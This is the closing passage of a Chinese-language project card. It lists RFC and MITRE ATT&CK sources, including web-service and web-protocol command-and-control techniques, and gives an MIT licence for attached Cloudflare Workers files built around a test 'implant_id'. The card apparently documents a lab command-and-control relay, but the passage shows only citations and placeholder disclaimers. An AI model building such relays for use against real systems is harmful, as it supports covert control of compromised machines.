| RFC 8259 / RFC 9110 / RFC 6585 | <https://www.rfc-editor.org/rfc/rfc8259> ；<https://www.rfc-editor.org/rfc/rfc9110> ；<https://www.rfc-editor.org/rfc/rfc6585> | JSON 语法；HTTP 200/204/401/404/413/503 状态码语义与 `Cache-Control: no-store` | IETF Trust 文档许可（仅引用编号与事实） |
| MITRE ATT&CK：T1102.002 与 T1071.001 | <https://attack.mitre.org/techniques/T1102/002/> ；<https://attack.mitre.org/techniques/T1071/001/> | Web Service: Bidirectional Communication；Application Layer Protocol: Web Protocols（Command and Control） | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本卡文字与所附 `wrangler.toml`、`migrations/0001_init.sql`、`worker.js`、`selftest.mjs` 示例为项目原创内容，采用 MIT 许可（项目补写，编写日期 2026-12-23）。文中引用的 Cloudflare Workers/KV/D1/Wrangler/Logpush 产品名、配置项与指标字段名、Node.js、SQLite、IETF RFC 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实说明；本卡未复制第三方仓库代码，也不构成对第三方组件的再授权。

文中所有 ID（任务 ID、合成 UUID 说明、实现内常量）、`lab.test`、`/api/v1`、测试 `implant_id`、令牌格式串与时间戳均为占位符、RFC 保留示例域、回环地址或合成测试值，不含真实 Cloudflare 账号 ID、真实域名、公网 IP、真实令牌、凭据或密钥。

取得日期：2026-12-23。

证据状态：文档核对

